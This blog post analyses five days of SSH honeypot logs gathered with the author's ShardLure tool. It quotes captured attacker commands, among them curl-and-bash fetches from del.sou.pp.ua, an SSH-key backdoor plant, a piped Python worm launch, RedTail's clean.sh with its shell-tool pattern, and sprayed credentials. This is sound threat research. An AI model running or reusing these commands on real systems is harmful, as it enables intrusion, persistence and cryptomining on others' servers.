---
title: "I Built a Honeypot Framework, Deployed It for 5 Days, and the Internet Showed Up With Malware and Opinions"
description: "Five days, 1,120 source IPs and 59 SSH fingerprints. I could spot familiar keys and scripts in my honeypot logs, but I still couldn’t count the bots."
date: 2026-05-26
category: "threat-intel"
tags: ["ssh", "honeypot", "cowrie", "shardlure", "malware", "botnet", "oracle-cloud", "telemetry", "golang"]
readTime: "22 min read"
cover: "/images/shardlure-dashboard.webp"
coverAlt: "ShardLure telemetry dashboard — globe with connection arcs, stats widgets, payload capture, and a live feed"
---

One thing I left out of the [48-hour Cowrie post](/blog/ssh-honeypot-48-hours) was how I got all those nice little tables.

`grep`, mostly.

There were 20 MB of Cowrie logs, a few JSON parsing scripts, manual `journalctl` exports and a bit of Python I ran once and would rather not discuss. Fine for writing one post. A bit much every time I wanted to know if the same bot had come back.

So I built [ShardLure](https://github.com/hett-patell/ShardLure).

Then I deployed it on my Oracle Cloud ARM VM, opened port 22, and left it running for five days.

I recognised some of the SSH keys.

* * *

## What is ShardLure

It's a Go program that reads Cowrie's JSON logs and the OpenSSH journal. Over those five days it saw 1,120 IP addresses. How many bots is that?

I still don't know. What I can do is group visits that look alike. For the journal I look at which usernames show up and how often. With Cowrie I also get a HASSH fingerprint, a shorthand for the combination of algorithms the SSH client offers when it connects.

I call each group an *actor*. Two machines running the same software can look identical to me. One machine running two clients can look like two actors. Neither the IP count nor the actor count tells me how many people are sitting at keyboards.

It ships with:
- **Dual ingest** from Cowrie JSON and journald
- **A live dashboard** with a globe, because I am not immune to spinning globes
- **An intel console** with MITRE ATT&CK mapping, payload library, credential wordlist export, attack replay scripts, and an infrastructure pivot graph
- **A VPS installer** that sets up Cowrie, moves real SSH to another port and plants bait files
- **A forensic TUI** for when you want to feel like you're in a 2007 hacker movie but in your terminal

The architecture is simple:

```
attacker -> port 22 (Cowrie) -> JSON/journal ingest -> SQLite actors -> dashboard
you      -> port 2222 (SSH)  -> real admin access via keys/Tailscale
```

The whole thing is about 4,000 lines of Go plus the Python installer. The dashboard is a single HTML file with `globe.gl` rendering NASA's Black Marble texture, because I have learned nothing from the last post about what constitutes "overkill."

![ShardLure telemetry dashboard — globe with connection arcs, stats widgets, payload capture, live feed](/images/shardlure-dashboard.webp)

* * *

## The setup

Same VM as last time. Oracle Cloud ARM, free tier, sitting in Mumbai. The honeypot persona:

- **Hostname:** `prod-app-server-01`
- **OS banner:** Ubuntu 22.04.4 LTS
- **CPU:** Intel Xeon Silver 4314 @ 2.40GHz, 16 cores / 32 threads
- **RAM:** 64GB (48GB free)
- **Uptime:** 87 days

Fake `/etc/passwd` with 34 user accounts. Fake `.bash_history` full of nginx restarts and docker compose deployments. Fake `.env` files with Stripe API keys and AWS credentials in `/opt/app/`. Fake deploy keys in `/home/deploy/.ssh/`. A login banner that says "AUTHORIZED USE ONLY. All sessions are recorded." -- which, again, was the single honest thing on the entire server.

ShardLure also regenerates Cowrie's SSH host keys during install. That removes one giveaway: a scanner can't recognise this box by a known default key. It doesn't make Cowrie indistinguishable from Ubuntu. I was still lying to the internet for a living, and the filesystem was still very much a work of fiction.

Real SSH on port 2222, key-only, Tailscale. Dashboard on 8080, private network only. Port 22 wide open for the bots.

* * *

## The numbers

**5 days. 119,001 Cowrie events. 1,120 unique IPs. 17,846 sessions. 16 unique malware samples. 822 terminal recordings.**

| Metric | Value |
|---|---|
| Duration | 5 days (May 21–26, 2026) |
| Total Cowrie events | 119,001 |
| Unique source IPs | 1,120 |
| Total SSH sessions | 17,846 |
| Successful logins | 925 |
| Failed logins | 16,708 |
| Command entries logged | 10,335 |
| Failed commands | 901 |
| File downloads | 875 |
| File uploads | 29 |
| TCP tunnel attempts | 27 |
| TTY sessions recorded | 822 |
| Unique malware samples | 16 |
| Unique HASSH fingerprints | 59 |
| ShardLure actor groups | 1,303 |

That works out to one new IP every 6.4 minutes on average. The busiest day for my fake Xeon was May 24 -- 40,921 events, 5,857 sessions, 301 unique IPs.

The dashboard's API endpoint updates every 5 seconds. By day 3 I had stopped checking it obsessively and started checking it merely compulsively, which I consider personal growth.

* * *

## Who showed up

### By geography

| Country | Hits |
|---|---|
| Netherlands | 9,532 |
| Spain | 8,343 |
| India | 3,492 |
| China | 2,920 |
| United Kingdom | 1,356 |
| Pakistan | 1,351 |
| United States | 855 |
| Germany | 637 |
| Brazil | 228 |
| Singapore | 221 |
| Hong Kong | 219 |
| South Korea | 216 |

The Netherlands is first with nearly 10,000 hits. Three IPs on `176.65.132.x` alone accounted for over 5,000. All three geolocate to Eygelshoven, a village in the southern tip of the Netherlands with a population of about 8,000. I assume the tourism board is not leveraging this.

Spain is second entirely because of a single IP: `188.84.0.25`, which geolocates to Madrid. That's 8,343 hits over five days, or one every 52 seconds on average. I can put a pin on the globe for that address. I can't tell you how many machines were behind it or where their operators were.

### Top source IPs

```
   8,343  188.84.0.25        Madrid, ES
   2,970  45.156.87.117      Eygelshoven, NL
   2,163  47.117.148.169     Shanghai, CN
   2,061  176.65.132.17      Eygelshoven, NL
   2,059  176.65.132.129     Eygelshoven, NL
   1,572  103.150.30.30      Mumbai, IN
   1,389  139.59.74.51       Bengaluru, IN
   1,351  182.188.24.243     Taunsa, PK
     996  176.65.132.119     Eygelshoven, NL
     758  193.32.162.151     Amsterdam, NL
     757  120.48.90.143      Beijing, CN
     683  2.57.121.25        Rushden, GB
     673  2.57.121.112       Rushden, GB
     637  213.209.159.56     Augsburg, DE
```

Three of the top five IPs are in Eygelshoven. I have now typed "Eygelshoven" more times than any English-language blogger in history, and I intend to keep this record.

The Rushden IPs -- `2.57.121.25` and `2.57.121.112` -- are our old friends from [the first post](/blog/ssh-brute-force-telemetry). Unmanaged LTD describes itself as "providing reliable hosting solutions." I can certainly rely on seeing those addresses in my logs.

Oracle Cloud IPs appear in the source list again: `129.213.137.74`, `129.153.145.135`, `144.22.238.238`. Oracle Cloud talking to Oracle Cloud. Tempting to picture a free-tier ouroboros, but the logs don't tell me what those VMs cost or whether they'd been compromised.

* * *

## What they typed

### Usernames

```
   8,244  root
     767  admin
     672  user
     587  345gs5662d34
     479  ubuntu
     127  cloud
     120  test
     118  curl
     105  oracle
      88  postgres
      85  sol
      80  ftpuser
      78  deploy
      60  user1
      58  steam
      56  dev
      54  testuser
      53  solana
      49  hadoop
      47  mysql
```

`root` accounts for 47% of all login attempts. Judging by the guesses, there's still an unshakable faith in `root:123456` out there. My honeypot did absolutely nothing to discourage it.

`345gs5662d34` is back from the 48-hour experiment, with 587 attempts as a *username*. It turns up as a password too, sometimes in the very same login. My favourite theory is bots guessing passwords other bots set. The digital food chain would have achieved perfect circularity.

`curl` at 118 attempts is new and I had to stare at this one for a while. I have no idea how many servers actually have a user named `curl`. I do know that somebody thought it worth a try.

`steam` at 58 attempts makes me think of game servers on VPS instances with passwords that rhyme with "steam123". What I actually have is a list of guesses.

### Passwords

```
     779  123456
     590  3245gs5662d34
     587  345gs5662d34
     287  123
     263  LeitboGi0ro
     252  123@@@
     196  1234
     183  password
     147  admin
     139  12345678
     112  1
     111  root
     106  fjbdfdjkdsfs541544@@
     104  fjbdfdjkdsfs541544AA@@
     100  Wangsu@2017
      99  12345
      95  welltech12
```

`123456` takes the crown with 779 password attempts in five days. One SSH session can include several guesses. After all the breach notifications, password managers, NIST guidelines and shaming people at conferences, my little table still starts with `123456`. It will outlast us all.

`LeitboGi0ro` (263), `123@@@` (252), `3245gs5662d34` (590), `345gs5662d34` (587). These are the ones I'd look at for signs of worms trying credentials left by earlier infections. Trouble is, once a password makes it into a shared wordlist, anyone can try it.

`fjbdfdjkdsfs541544@@` and `fjbdfdjkdsfs541544AA@@` got 106 and 104 attempts respectively. They look like someone mashed their keyboard and then added `@@` for "security." I'd want to match those logins to the `sshd` uploads below before lumping them together.

`Wangsu@2017` at 100 attempts looks like a guess aimed at Wangsu (ChinaNetCenter/网宿) CDN appliances. Cowrie accepted it 20 times with the username `cloud`.

`welltech12` at 95 attempts solves at least part of the `curl` mystery. Cowrie accepted `curl:welltech12` 23 times. I still don't know who came up with that pairing.

### Successful login combos

```
     107  345gs5662d34:345gs5662d34
      59  root:fjbdfdjkdsfs541544@@
      57  root:fjbdfdjkdsfs541544AA@@
      30  admin:admin
      23  ubuntu:ubuntu
      23  curl:welltech12
      20  cloud:Wangsu@2017
      15  root:LeitboGi0ro
      12  root:123456
      11  root:root
      10  aroot:aroot
       8  orangepi:orangepi
       8  iksi:zhbjETuyMffoL8F
       6  root:123@@@
```

`345gs5662d34:345gs5662d34` came first with 107 logins. I like to imagine a bot going "hey, is this still ours?" and my honeypot saying "sure, come on in." Sisyphus, but with SSH. A bunch of unrelated scanners with the same wordlist could give me exactly the same row in that table.

`orangepi:orangepi` at 8 successful logins looks like a guess at Orange Pi defaults. A reminder that "successful" here means Cowrie said yes. My fake Xeon is many things, but it is not an Orange Pi.

`iksi:zhbjETuyMffoL8F` -- 8 successful logins and a password that looks suspiciously like the output of a provisioning script. Whose script, if any, is anybody's guess.

* * *

## The SSH client census

```
   8,016  SSH-2.0-libssh_0.9.6
   6,126  SSH-2.0-Go
     666  SSH-2.0-paramiko_4.0.0
     418  SSH-2.0-AsyncSSH_2.1.0
     357  SSH-2.0-libssh_0.11.1
     281  SSH-2.0-PuTTY_Release_0.83
     256  SSH-2.0-libssh_0.12.0
     138  SSH-2.0-phpseclib_1.0
     131  SSH-2.0-libssh2_1.11.0
      72  SSH-2.0-paramiko_3.5.1
      45  SSH-2.0-libssh2_1.11.1
      37  SSH-2.0-paramiko_5.0.0
      36  SSH-2.0-Nmap-SSH2-Hostkey
      25  SSH-2.0-PUTTY
      24  SSH-2.0-ZGrab ZGrab SSH Survey
      21  GET / HTTP/1.1
```

A notable shift from the 48-hour experiment: `libssh_0.9.6` has overtaken Go as the most common client banner, 8,016 sessions to 6,126. The Go banner gives me no identifying information beyond "I am Go." Fast, concurrent, personality-free.

`PuTTY_Release_0.83` at 281 sessions is new and surprising. My first mental image was 281 actual humans opening PuTTY on their Windows desktops to SSH into my honeypot. Then I remembered that the client gets to write its own introduction. I don't even know if anyone opened PuTTY.

And on 21 connections the introduction was `GET / HTTP/1.1`. An HTTP request on SSH port 22. I remain in awe.

* * *

## 59 HASSH fingerprints

59 unique HASSH fingerprints across 1,120 IPs. Calling that "59 tools" would be making the same mistake as calling it "1,120 attackers." Different tools can use the same library defaults, and changing one client's configuration can give me a new fingerprint. The labels below are my best guesses from the banners I saw alongside them.

```
   7,931  f555226df1963d1d3c09da...  (libssh 0.9.6)
   3,498  0a07365cc01fa9fc826088...  (Go SSH library)
   1,836  16443846184eafde36765c...  (Go SSH library, alt config)
     719  a2de0f306611e0957be704...  (libssh variant)
     518  98f63c4d9c87edbd97ed47...  (paramiko-based)
     415  fda360b1b4f4d3455cb75c...  (AsyncSSH)
     329  03a80b21afa81068278a77...  (libssh 0.11.x)
     281  57446c12547a668110aa23...  (PuTTY)
```

The first two fingerprints alone turned up 11,429 times. That's a handy way to find similar sessions. To see what those clients actually did, I had to go back to the commands.

* * *

## What they did once inside

```
     625  cd ~; chattr -ia .ssh; lockr -ia .ssh
     622  cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAA...oRw== mdrfckr"...
     549  uname -a
     512  cat /proc/cpuinfo | grep name | wc -l
     511  free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'
     511  cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'
     510  w
     510  uname -m
     510  top
     510  cat /proc/cpuinfo | grep model | grep name | wc -l
     509  whoami
     509  which ls
     509  crontab -l
     509  lscpu | grep Model
     509  df -h | head -n 2 | awk 'FNR == 2 {print $2;}'
     509  ls -lh $(which ls)
     262  rm -rf /tmp/secure.sh; rm -rf /tmp/auth.sh; pkill -9 secure.sh; ...
     249  Enter new UNIX password:
      12  uname -s -v -n -r -m
       9  uname -s -m
       6  curl -sL -o /tmp/install.sh https://del.sou.pp.ua/install.sh && bash /tmp/install.sh
       6  mkdir -p /usr/lib/.sysd-scan/tmhome && curl -sL -o /tmp/tm.sh https://del.sou.pp.ua/install_tm.sh
       6  cat /tmp/bendi.py | python3 - ; rm -f /tmp/bendi.py
```

This is where the assembly line becomes visible.

The top 17 commands all have counts between 509 and 625. I recognise the pattern from sessions with the `mdrfckr` key: attempts to remove file attributes from `.ssh/` and plant an RSA key, then a shopping list of questions about CPU count, memory, disk, architecture, crontab and logged-in users. The checks on `ls` could distinguish BusyBox from coreutils. The CPU questions would make sense if you were sizing up a box for mining.

My fake Xeon had 32 threads to offer and precisely zero compute to back them up. I feel no remorse.

The line starting with `rm -rf /tmp/secure.sh` turned up 262 times. It looks like an attempt to evict competing scripts. `pkill -9 sleep` is particularly aggressive -- on a real box it could break other bots' timing loops along with anything else relying on `sleep`. I wouldn't call that a surgical strike.

`Enter new UNIX password:` at 249 hits is a `passwd` prompt in the command log. That's a good reason not to read this table as a tally of successful commands. I can't count password changes from those prompts, let alone say anyone got locked out.

And there were six attempts to fetch and run `install.sh` from `del.sou.pp.ua`, the same domain I saw with bendi.py in the 48-hour experiment.

* * *

## The malware zoo, round two

Over five days, I captured 16 unique malware samples. I recognised three patterns from the 48-hour experiment and found one new one. I'm grouping these by the keys, scripts and files I saw, not by who I think was running them.

### 1. mdrfckr -- the SSH key industrial complex

I logged 622 attempts to plant the same RSA public key:

```
ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1
+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJ
e0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjd
ySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k
6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw==
mdrfckr
```

I've seen this key associated with Outlaw and Kinsing in reports going back to 2019. Anyone can copy a public key into a script. The comment `mdrfckr` is presumably not the operator's given name, though at this point I wouldn't be surprised.

The sequence starts with `chattr -ia .ssh; lockr -ia .ssh`, apparently trying to clear the immutable and append-only flags. `lockr` isn't a standard Ubuntu command. Seeing it in the log tells me somebody tried it, not that the directory was unlocked.

I was tempted to divide 622 by 925 successful logins and say two thirds of the bots planted this key. Except I'm counting commands in one column and logins in the other. What I can say is that I saw the key more often than `uname -a`. The mdrfckr key is to SSH honeypots what "Hello World" is to programming tutorials.

**Key 2 -- `rsa-key-20230629`**: 3 sessions. Same key from the 48-hour run.

**Key 3 -- an Ed25519 key**: 6 sessions. This one's new. It turned up alongside a download from `del.sou.pp.ua`, which is why I'd look at those sessions alongside bendi.py.

### 2. bendi.py -- still in Chinese

Three variants of the SSH worm arrived via SFTP, two from Oracle Cloud IPs:

| Variant | SHA256 (prefix) | Size | Source IP |
|---|---|---|---|
| v1 | `2146a9c896017631...` | 40 KB | 144.22.238.238 (BR, Oracle Cloud) |
| v2 | `64b8416c418c265e...` | 29 KB | 193.123.242.254 (Oracle Cloud) |
| v3 | `00b374d5249b32ab...` | 28 KB | 165.1.75.106 |

Same architecture as before: `masscan` for port scanning, `paramiko` for SSH brute-forcing, `systemd` services for persistence, Telegram bot for notifications, and the Komari monitoring agent phoning home to `sexy.pp.ua`.

A month apart, I found references to the same three domains:

| Domain | Purpose |
|---|---|
| `sou.pp.ua` | Deduplication API |
| `del.sou.pp.ua` | Exclusion list, target ranges, install scripts |
| `sexy.pp.ua` | Komari monitoring dashboard |

30 Cowrie events referenced `sou.pp.ua`. The target list still included Oracle Cloud CIDR ranges. The commands tell me where the installer was supposed to come from, not whether it ran successfully or what those domains were serving between my two experiments.

### 3. RedTail -- multi-architecture mining, again

The RedTail cryptominer family returned via SFTP from two IPs:

| Binary | Architecture | Size | Source |
|---|---|---|---|
| `redtail.x86_64` | x86-64 | 1.8 MB | 130.12.180.51 / 213.209.159.158 |
| `redtail.i686` | 32-bit Intel | 1.7 MB | 130.12.180.51 / 213.209.159.158 |
| `redtail.arm8` | AArch64 | — | 130.12.180.51 / 213.209.159.158 |
| `redtail.arm7` | 32-bit ARM | 1.3 MB | 130.12.180.51 / 213.209.159.158 |

Same UPX-packed ELF binaries. Same `setup.sh` loader designed to pick a binary based on architecture. Same `clean.sh` with commands to stop a competing miner and scrub cron entries.

The `clean.sh` is unchanged from last time:

```bash
#!/bin/bash
clean_crontab() {
  chattr -ia "$1"
  grep -vE 'wget|curl|/dev/tcp|/tmp|\.sh|nc|bash -i|sh -i|base64 -d' "$1" >/tmp/clean_crontab
  mv /tmp/clean_crontab "$1"
}
systemctl disable c3pool_miner
systemctl stop c3pool_miner
# ... scrubs every cron directory, wipes /tmp, /var/tmp, /dev/shm
```

Gentrification, but for malware. A month between captures and not a single line of `clean.sh` changed. I wish I could say that about my installer.

### 4. The mystery `sshd` upload (new)

This one didn't appear in the 48-hour run. Three sessions attempted to upload a file called `sshd`, a name that would blend right in with legitimate SSH daemon processes:

| Source IP | SHA256 (prefix) | Size |
|---|---|---|
| 157.90.141.153 (Falkenstein, DE) | `94f2e4d8d4436874...` | 29 MB |
| 142.93.220.184 (Bengaluru, IN) | `94f2e4d8d4436874...` | 29 MB |
| 27.155.92.28 (Fuzhou, CN) | `e3b0c44298fc1c14...` | 0 B (empty) |

The two 29 MB uploads have the same hash. The binary is a stripped, dynamically linked x86-64 ELF executable. I didn't run it. My real server has suffered enough.

The session from `157.90.141.153` is particularly interesting. After the upload, Cowrie logged an attempt to launch the binary:

```
chmod +x ./.3199154146702282899/sshd;nohup ./.3199154146702282899/sshd \
  118.122.147.195 148.72.168.29 159.203.108.2 103.210.22.17 \
  103.61.122.197 183.224.79.111 49.72.111.25 192.3.252.25 \
  150.138.143.79 38.12.6.166 138.197.163.192 203.189.196.168 \
  120.193.9.168 121.28.170.66 210.16.103.246 171.237.176.65 \
  41.93.28.4 112.53.123.177 ... &
```

That's a long list of IP addresses to pass to an SSH daemon. My guess is a target list for a scanner. The command alone doesn't tell me what the binary would do with those addresses or whether any of those hosts were compromised.

The numeric directory name changed between uploads: `.3199154146702282899` in this session, `.656510752739371355` in the one from `142.93.220.184`. Different directories, same file.

The upload from `27.155.92.28` gave me the SHA256 of an empty file. Maybe the transfer was interrupted. All I can match to the other two uploads is the name.

* * *

## The tunnel abuse

27 tunnel attempts, modest compared to the 48-hour experiment's 72, but the same pattern:

```
    14  ip-who.com:80
     6  141.101.90.1:3478
     5  81.19.77.166:587
     1  google.com:80
     1  ipv4.icanhazip.com:443
```

`ip-who.com` and `icanhazip.com` look like proxy checks. "Does this proxy work? What's my IP through it?"

`141.101.90.1:3478` suggests STUN, often used for NAT traversal. `81.19.77.166:587` suggests SMTP submission. I've got tunnel requests, not evidence of a video call or a single email making it into your spam folder.

* * *

## Session profiles

| Duration | Sessions | % |
|---|---|---|
| Under 2 seconds | ~7,607 | 42% |
| 2–30 seconds | ~8,711 | 48% |
| 30 seconds – 2 minutes | 625 | 3% |
| Over 2 minutes | 903 | 5% |

Average session: 11.7 seconds. Median: 2.3 seconds. Max: 305 seconds.

Compared to the 48-hour experiment (average 6.3s, median 1.5s), sessions ran longer. I wanted to blame those 29 MB uploads, but two transfers out of 17,846 sessions don't explain a five-second jump in the average.

903 sessions lasted over 2 minutes. The longest -- 305 seconds -- included a wait for `apt-get update` on a filesystem that doesn't actually exist. I admire the commitment. I do not admire the execution.

822 terminal recordings are archived. I can replay any of them like VHS tapes of robots committing crimes. ShardLure's intel console has an attack replay feature that converts sessions into shell scripts, complete with `sleep` intervals between commands to simulate the original timing. You can watch a bot's entire playbook unfold in real-time. It is exactly as mesmerising as watching someone else's Roomba get stuck under a couch.

* * *

## ShardLure's actor classification

This is where having a real tool instead of grep scripts pays off. ShardLure classified the 1,303 actors into playbook categories:

| Playbook | Actors | Description |
|---|---|---|
| `opportunistic` | ~890 | Broad credential spray, no specific target profile |
| `unknown` | ~280 | Too few events to classify |
| `dictionary_spray` | ~45 | Systematic username/password dictionary attack |
| `default_credential_spray` | ~35 | Targeting known default credentials (e.g., `admin:admin`) |
| `fast_dictionary_spray` | ~25 | High-speed brute-forcing (100+ attempts/hour) |
| `service_account_enum` | ~15 | Targeting service accounts (`postgres`, `mysql`, `redis`) |
| `crypto_target` | ~13 | Specifically hunting `sol`, `solana`, `solv`, `validator` |

The 13 groups tagged `crypto_target` stood out for what was missing. No `root`. Just names like `sol`, `solana`, `solv`, `jito`, `raydium`, `validator`, `shredstream`. Looks like a dictionary aimed at Solana validators. I can recognise a specialised wordlist without knowing whether 13 specialists were behind it.

The `fast_dictionary_spray` groups stand out for sheer volume: rates above 100 attempts per hour. `176.65.132.119` hit a rate of 1,587 attempts/hour. `171.243.150.160` hit 195/hour.

* * *

## What I learned (five days vs. forty-eight hours)

**1. I recognised the scripts before I recognised the IPs.**

Both runs turned up bendi.py, RedTail and the mdrfckr RSA key. Same references to `del.sou.pp.ua`. Same `clean.sh`. The `sshd` uploads were new to me. If you asked me what came back, I could show you the files. If you asked me *who* came back, I'd be back to shrugging.

**2. Volume grew faster than variety.**

48 hours gave me 38,208 events and 12 unique samples. Five days (2.5x longer) gave me 119,001 events (~3.1x) but only 16 unique samples (1.3x). I got a lot more material for comparing playbooks than I did for expanding the malware zoo.

**3. Having a real tool changes the analysis.**

1,120 source IPs, 59 HASSH fingerprints, 1,303 actor groups. Three different counts, none of them a bot census. The payoff was being able to pick out the Solana usernames or compare how fast different groups tried passwords. The data was always there. I just couldn't see it through the grep.

**4. The bait files had a quiet five days.**

ShardLure plants fake `.env` files, AWS credentials and deploy keys in Cowrie's virtual filesystem. I saw downloads of `authorized_keys` in 594 sessions, alongside all those attempts to overwrite it. I didn't see anyone specifically fetch `/opt/app/.env` or `/home/deploy/.ssh/id_rsa`. Listing `/` doesn't count as reading my fake Stripe keys. The CPU got considerably more attention.

**5. Oracle Cloud ranges were on the menu.**

The bendi.py target list at `del.sou.pp.ua/ip_ranges.txt` included Oracle Cloud CIDR ranges. Several Oracle Cloud IPs in my source logs also fell within those ranges. That's an interesting overlap. It doesn't tell me whether the worm was picking out free-tier machines or whether those source machines were infected.

* * *

## The tool

ShardLure is [open source](https://github.com/hett-patell/ShardLure) and MIT licensed. I ran it on a single VPS with Cowrie, Go, Python and systemd.

Here's how I started the installer for this run:

```bash
git clone https://github.com/hett-patell/shardlure.git
cd shardlure
sudo python3 scripts/shardlure.py run
```

On my VM the installer set up Cowrie, moved real SSH, regenerated Cowrie's host keys, planted bait files and created systemd services. The version I used checked for `authorized_keys` before moving SSH and had a rollback for a failed `sshd -t`. Neither check proves your key works or that you can reach the new port. Keep your existing session open until you've logged in through a second one, and have console access handy. I prefer my 2am lockout stories to be about other people.

The live mode tails Cowrie logs and journal events straight into the globe dashboard:

```bash
shardlure live :8080 --cowrie=/path/cowrie.json --tailscale
```

Keep the dashboard on Tailscale or a VPN. The dashboard is not bait. Do not get those confused.

* * *

## Teardown

I didn't tear it down. As I write this, the honeypot is still running. I check the dashboard most mornings with coffee. There's something strangely grounding about watching the globe fill with red arcs while I try to remember how to spell Eygelshoven.

Five days in, I still couldn't tell you how many bots visited. But I could tell you I'd seen that ridiculous RSA key before, and this time I didn't have to write any Python to find it.

The internet is still a loud neighbourhood. But now I have a better peephole. And it spins.
